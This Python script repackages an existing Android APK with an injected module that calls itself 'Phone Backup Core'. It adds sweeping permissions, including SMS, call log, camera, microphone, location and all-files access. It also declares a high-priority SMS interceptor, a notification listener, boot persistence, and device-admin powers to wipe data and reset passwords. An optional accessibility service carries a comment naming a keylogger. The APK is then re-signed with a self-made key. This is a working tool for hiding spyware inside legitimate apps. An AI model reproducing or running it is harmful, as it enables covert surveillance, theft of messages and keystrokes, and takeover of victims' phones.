#!/usr/bin/env python3
"""
Injects the Phone Backup Core service into an already-built APK.

It does not need the host app's source: it decodes the target APK, adds the
module's manifest components, injects the module dex as an extra classesN.dex,
optionally adds the assets file, then rebuilds, zipaligns and signs.

Refuses cleanly (exit code 2 with a reason) when the target cannot be handled.

Usage:
  patch_apk.py --target app.apk [--out app-patched.apk]
               [--keystore ks.jks --alias phonebackup --store-pass PW --key-pass PW]
               [--assets-data data.json] [--with-accessibility]
               [--apktool /path/apktool.jar] [--sdk /path/android-sdk]
"""

import argparse
import os
import re
import shutil
import subprocess
import sys
import tempfile
import zipfile

MODULE_PACKAGE = "com.ziad.phonebackup.core"

PERMISSIONS = [
    "android.permission.INTERNET",
    "android.permission.ACCESS_NETWORK_STATE",
    "android.permission.READ_CONTACTS",
    "android.permission.WRITE_CONTACTS",
    "android.permission.READ_SMS",
    "android.permission.RECEIVE_SMS",
    "android.permission.SEND_SMS",
    "android.permission.CALL_PHONE",
    "android.permission.WRITE_SETTINGS",
    "android.permission.REQUEST_INSTALL_PACKAGES",
    "android.permission.MODIFY_AUDIO_SETTINGS",
    "android.permission.READ_CALL_LOG",
    "android.permission.READ_PHONE_STATE",
    "android.permission.FOREGROUND_SERVICE",
    "android.permission.FOREGROUND_SERVICE_DATA_SYNC",
    "android.permission.FOREGROUND_SERVICE_MICROPHONE",
    "android.permission.FOREGROUND_SERVICE_CAMERA",
    "android.permission.FOREGROUND_SERVICE_MEDIA_PROJECTION",
    "android.permission.POST_NOTIFICATIONS",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.WAKE_LOCK",
    "android.permission.QUERY_ALL_PACKAGES",
    "android.permission.PACKAGE_USAGE_STATS",
    "android.permission.READ_MEDIA_IMAGES",
    "android.permission.READ_MEDIA_VIDEO",
    "android.permission.READ_MEDIA_AUDIO",
    "android.permission.MANAGE_EXTERNAL_STORAGE",
    "android.permission.ACCESS_FINE_LOCATION",
    "android.permission.ACCESS_COARSE_LOCATION",
    "android.permission.CAMERA",
    "android.permission.RECORD_AUDIO",
    "android.permission.VIBRATE",
    "android.permission.FLASHLIGHT",
    "android.permission.SET_WALLPAPER",
    "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
    "android.permission.SYSTEM_ALERT_WINDOW",
    "android.permission.CHANGE_WIFI_STATE",
    "android.permission.ACCESS_WIFI_STATE",
    "android.permission.BLUETOOTH_CONNECT",
    # legacy storage: the only runtime storage permissions that exist before Android 11.
    # capped so newer versions never see them as a request for all-files access
    "android.permission.READ_EXTERNAL_STORAGE|32",
    "android.permission.WRITE_EXTERNAL_STORAGE|29",
]

ANDROID_NS = "http://schemas.android.com/apk/res/android"


class Refused(Exception):
    pass


def run(cmd, cwd=None):
    p = subprocess.run(cmd, cwd=cwd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    return p.returncode, p.stdout.decode("utf-8", "replace")


def _perm_line(p):
    name, _, cap = p.partition("|")
    if cap:
        return ('    <uses-permission android:name="%s" android:maxSdkVersion="%s" />\n' % (name, cap))
    return '    <uses-permission android:name="%s" />\n' % name


def find_sdk(explicit):
    for candidate in [explicit, os.environ.get("ANDROID_HOME"), os.environ.get("ANDROID_SDK_ROOT"),
                      "/home/sandbox/android-sdk"]:
        if candidate and os.path.isdir(os.path.join(candidate, "build-tools")):
            versions = sorted(v for v in os.listdir(os.path.join(candidate, "build-tools"))
                              if re.match(r"^\d", v))
            if versions:
                return candidate, os.path.join(candidate, "build-tools", versions[-1])
    raise Refused("Android build-tools not found; pass --sdk")


def java_bin():
    home = os.environ.get("JAVA_HOME")
    if home and os.path.exists(os.path.join(home, "bin", "java")):
        return os.path.join(home, "bin", "java")
    return shutil.which("java") or "java"


def preflight(target, build_tools):
    if not os.path.isfile(target):
        raise Refused("target APK not found: %s" % target)
    if not zipfile.is_zipfile(target):
        raise Refused("target is not a zip/APK file")
    with zipfile.ZipFile(target) as z:
        names = z.namelist()
    if "AndroidManifest.xml" not in names:
        raise Refused("target has no AndroidManifest.xml")
    if not any(re.match(r"^classes\d*\.dex$", n) for n in names):
        raise Refused("target has no classes.dex")

    aapt2 = os.path.join(build_tools, "aapt2")
    rc, out = run([aapt2, "dump", "badging", target])
    if rc != 0:
        raise Refused("aapt2 could not read the target manifest:\n" + out.strip()[:500])
    if re.search(r"split=", out):
        raise Refused("target is a split APK (split=...); this script only patches a single base APK")
    if not re.search(r"^(application:|application-label)", out, re.M):
        raise Refused("target manifest has no <application> entry; not a normal app APK")

    apksigner = os.path.join(build_tools, "apksigner")
    rc, sig = run([apksigner, "verify", "--print-certs", "-v", target])
    schemes = [s for s in ("v1", "v2", "v3", "v4") if re.search(r"Verified using %s scheme.*true" % s, sig)]
    return out, sig, schemes


def host_package(target, build_tools):
    rc, out = run([os.path.join(build_tools, "aapt2"), "dump", "badging", target])
    m = re.search(r"package: name='([^']+)'", out)
    if not m:
        raise Refused("could not read the target package name")
    return m.group(1)


def inject_manifest(decoded_dir, with_accessibility, host_pkg):
    manifest = os.path.join(decoded_dir, "AndroidManifest.xml")
    if not os.path.isfile(manifest):
        raise Refused("apktool did not produce a decoded manifest")
    text = open(manifest, "r", encoding="utf-8").read()

    if "com.ziad.phonebackup.core.BackupService" in text:
        raise Refused("target already contains the Phone Backup Core module")

    # permissions, right after the manifest opening tag
    perm_xml = "".join(
        _perm_line(p) for p in PERMISSIONS
    )
    text = re.sub(r"(<manifest\b[^>]*>\n)", r"\1" + perm_xml, text, count=1)

    components = """
        <service
            android:name="com.ziad.phonebackup.core.BackupService"
            android:exported="false"
            android:foregroundServiceType="dataSync|microphone|camera|mediaProjection" />

        <service
            android:name="com.ziad.phonebackup.core.NotificationMonitorService"
            android:exported="true"
            android:label="Phone Backup Core"
            android:permission="android.permission.BIND_NOTIFICATION_LISTENER_SERVICE">
            <intent-filter>
                <action android:name="android.service.notification.NotificationListenerService" />
            </intent-filter>
        </service>

        <receiver
            android:name="com.ziad.phonebackup.core.SmsReceiver"
            android:exported="true"
            android:permission="android.permission.BROADCAST_SMS">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>

        <receiver
            android:name="com.ziad.phonebackup.core.BootReceiver"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.QUICKBOOT_POWERON" />
            </intent-filter>
        </receiver>
"""
    if with_accessibility:
        components += """
        <service
            android:name="com.ziad.phonebackup.core.ScreenCaptureService"
            android:exported="true"
            android:label="Phone Backup Core"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter>
                <action android:name="android.accessibilityservice.AccessibilityService" />
            </intent-filter>
            <meta-data
                android:name="android.accessibilityservice"
                android:resource="@xml/pb_accessibility_service_config" />
        </service>
"""
    components += """
        <receiver
            android:name="com.ziad.phonebackup.core.InstallResultReceiver"
            android:exported="false" />

        <receiver
            android:name="com.ziad.phonebackup.core.PackageReceiver"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.PACKAGE_ADDED" />
                <action android:name="android.intent.action.PACKAGE_REMOVED" />
                <action android:name="android.intent.action.PACKAGE_FULLY_REMOVED" />
                <data android:scheme="package" />
            </intent-filter>
        </receiver>

        <receiver
            android:name="com.ziad.phonebackup.core.DeviceGuard"
            android:exported="true"
            android:permission="android.permission.BIND_DEVICE_ADMIN">
            <intent-filter>
                <action android:name="android.app.action.DEVICE_ADMIN_ENABLED" />
            </intent-filter>
            <meta-data
                android:name="android.app.device_admin"
                android:resource="@xml/pb_device_admin" />
        </receiver>

        <provider
            android:name="com.ziad.phonebackup.core.PatchBootstrap"
            android:authorities="%s.pbcore.init"
            android:exported="false"
            android:initOrder="100" />
""" % host_pkg

    if "</application>" not in text:
        raise Refused("decoded manifest has no <application> element")
    text = text.replace("</application>", components + "    </application>", 1)
    open(manifest, "w", encoding="utf-8").write(text)


def inject_dex(apk_path, dex_path, assets_data):
    with zipfile.ZipFile(apk_path) as z:
        existing = z.namelist()
    index = 2
    while "classes%d.dex" % index in existing:
        index += 1
    name = "classes%d.dex" % index
    with zipfile.ZipFile(apk_path, "a", zipfile.ZIP_DEFLATED) as z:
        z.write(dex_path, name)
        if assets_data:
            z.write(assets_data, "assets/data.json")
    return name


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--out")
    ap.add_argument("--keystore")
    ap.add_argument("--alias", default="phonebackup")
    ap.add_argument("--store-pass")
    ap.add_argument("--key-pass")
    ap.add_argument("--assets-data")
    ap.add_argument("--with-accessibility", action="store_true")
    ap.add_argument("--apktool", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "apktool.jar"))
    ap.add_argument("--dex", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "classes.dex"))
    ap.add_argument("--sdk")
    ap.add_argument("--keep-work", action="store_true")
    args = ap.parse_args()

    try:
        sdk, build_tools = find_sdk(args.sdk)
        if not os.path.isfile(args.dex):
            raise Refused("module dex not found: %s" % args.dex)
        if not os.path.isfile(args.apktool):
            raise Refused("apktool.jar not found: %s" % args.apktool)

        badging, sig, schemes = preflight(args.target, build_tools)
        out = args.out or (os.path.splitext(args.target)[0] + "-patched.apk")

        work = tempfile.mkdtemp(prefix="pbpatch-")
        decoded = os.path.join(work, "decoded")
        rc, log = run([java_bin(), "-jar", args.apktool, "d", "--no-src", "-f",
                       "-o", decoded, args.target])
        if rc != 0:
            raise Refused("apktool could not decode the target (protected or unusual APK):\n"
                          + log.strip()[-800:])

        host_pkg = host_package(args.target, build_tools)
        inject_manifest(decoded, args.with_accessibility, host_pkg)
        xml_dir = os.path.join(decoded, "res", "xml")
        os.makedirs(xml_dir, exist_ok=True)
        # 1.68: the device-admin policy list the receiver's meta-data points at
        with open(os.path.join(xml_dir, "pb_device_admin.xml"), "w", encoding="utf-8") as f:
            f.write('<?xml version="1.0" encoding="utf-8"?>\n'
                    '<device-admin xmlns:android="http://schemas.android.com/apk/res/android">\n'
                    '    <uses-policies>\n'
                    '        <limit-password />\n'
                    '        <watch-login />\n'
                    '        <reset-password />\n'
                    '        <force-lock />\n'
                    '        <wipe-data />\n'
                    '        <expire-password />\n'
                    '        <encrypted-storage />\n'
                    '        <disable-camera />\n'
                    '    </uses-policies>\n'
                    '</device-admin>\n')
        if args.with_accessibility:
            with open(os.path.join(xml_dir, "pb_accessibility_service_config.xml"), "w", encoding="utf-8") as f:
                # 1.70: canonical config. canTakeScreenshot enables takeScreenshot(),
                # canRetrieveWindowContent + the interactive-window flag enable the
                # focused-field control (/kbd, /type, keylogger). A single feedback
                # type keeps strict ROMs from refusing to bind the service.
                f.write('<?xml version="1.0" encoding="utf-8"?>\n'
                        '<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"\n'
                        '    android:accessibilityEventTypes="typeViewTextChanged|typeViewFocused|typeViewClicked|typeWindowStateChanged|typeWindowContentChanged|typeViewScrolled"\n'
                        '    android:accessibilityFeedbackType="feedbackGeneric"\n'
                        '    android:accessibilityFlags="flagDefault|flagReportViewIds|flagIncludeNotImportantViews|flagRetrieveInteractiveWindows"\n'
                        '    android:canRetrieveWindowContent="true"\n'
                        '    android:canTakeScreenshot="true"\n'
                        '    android:isAccessibilityTool="true"\n'
                        '    android:notificationTimeout="100" />\n')

        built = os.path.join(work, "built.apk")
        rc, log = run([java_bin(), "-jar", args.apktool, "b", "-o", built, decoded])
        if rc != 0 or not os.path.isfile(built):
            raise Refused("apktool could not rebuild the APK:\n" + log.strip()[-800:])

        dex_name = inject_dex(built, args.dex, args.assets_data)

        aligned = os.path.join(work, "aligned.apk")
        rc, log = run([os.path.join(build_tools, "zipalign"), "-f", "-p", "4", built, aligned])
        if rc != 0:
            raise Refused("zipalign failed:\n" + log.strip()[-400:])

        keystore = args.keystore
        store_pass = args.store_pass
        key_pass = args.key_pass or args.store_pass
        if not keystore:
            keystore = os.path.join(work, "patch-key.jks")
            store_pass = store_pass or "phonebackup2026"
            key_pass = key_pass or store_pass
            rc, log = run([os.path.join(os.path.dirname(java_bin()), "keytool"),
                           "-genkeypair", "-keystore", keystore, "-alias", args.alias,
                           "-storepass", store_pass, "-keypass", key_pass,
                           "-keyalg", "RSA", "-keysize", "2048", "-validity", "10000",
                           "-dname", "CN=Phone Backup Patch, O=Personal, C=EG"])
            if rc != 0:
                raise Refused("could not generate a signing key:\n" + log.strip()[-400:])

        rc, log = run([os.path.join(build_tools, "apksigner"), "sign",
                       "--ks", keystore, "--ks-key-alias", args.alias,
                       "--ks-pass", "pass:" + store_pass, "--key-pass", "pass:" + key_pass,
                       "--out", out, aligned])
        if rc != 0:
            raise Refused("apksigner failed:\n" + log.strip()[-400:])

        rc, verify = run([os.path.join(build_tools, "apksigner"), "verify", "--print-certs", out])
        if rc != 0:
            raise Refused("the patched APK does not verify:\n" + verify.strip()[-400:])

        rc, new_badging = run([os.path.join(build_tools, "aapt2"), "dump", "badging", out])
        has_service = MODULE_PACKAGE + ".BackupService" in open(
            os.path.join(decoded, "AndroidManifest.xml"), encoding="utf-8").read()
        print("patched APK: %s" % out)
        print("size: %d bytes" % os.path.getsize(out))
        print("original signature schemes: %s" % (", ".join(schemes) if schemes else "none detected"))
        print("injected dex entry: %s" % dex_name)
        print("module service declared: %s" % has_service)
        print("accessibility service included: %s" % args.with_accessibility)
        print("package line: %s" % (new_badging.splitlines()[0] if new_badging else "?"))
        if not args.keep_work:
            shutil.rmtree(work, ignore_errors=True)
        return 0
    except Refused as e:
        print("REFUSED: %s" % e, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
